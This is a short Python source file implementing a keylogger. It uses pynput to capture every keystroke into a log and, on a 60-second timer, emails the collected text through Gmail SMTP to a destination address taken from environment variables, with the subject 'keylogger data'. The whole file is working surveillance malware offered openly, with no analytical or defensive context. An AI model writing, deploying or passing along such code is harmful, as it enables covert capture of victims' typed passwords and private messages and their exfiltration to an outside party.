from pynput import keyboard
import smtplib
from email.mime.text import MIMEText
from threading import Timer
import os
from dotenv import load_dotenv


# email
load_dotenv()
EMAIL_ORIGEM = os.getenv("EMAIL_ORIGEM")
EMAIL_DESTINO = os.getenv("EMAIL_DESTINO")
SENHA_EMAIL = os.getenv("SENHA_EMAIL")


log = ""


def send_email():
    global log
    if log:
        msg = MIMEText(log)
        msg['SUBJECT'] = "keylogger data"
        msg['From'] = EMAIL_ORIGEM
        msg["To"] = EMAIL_DESTINO

        try:
            server = smtplib.SMTP("smtp.gmail.com", 587)
            server.starttls()
            server.login(EMAIL_ORIGEM, SENHA_EMAIL)
            server.send_message(msg)
            print("email sent")
            server.quit()

        except Exception as e:
            print(f"erro: {e}")

        log = ""

    Timer(60, send_email).start()


def on_press(key):
    global log
    try:
        log += key.char
    except AttributeError:
        if key == keyboard.Key.space:
            log += " "
        elif key == keyboard.Key.tab:
            log += "\t"
        elif key == keyboard.Key.enter:
            log += "\n"
        elif key == keyboard.Key.backspace:
            log += " "
        elif key == keyboard.Key.esc:
            log += "[ESC]"
        else:
            pass


with keyboard.Listener(on_press=on_press) as listener:
    send_email()
    listener.join()
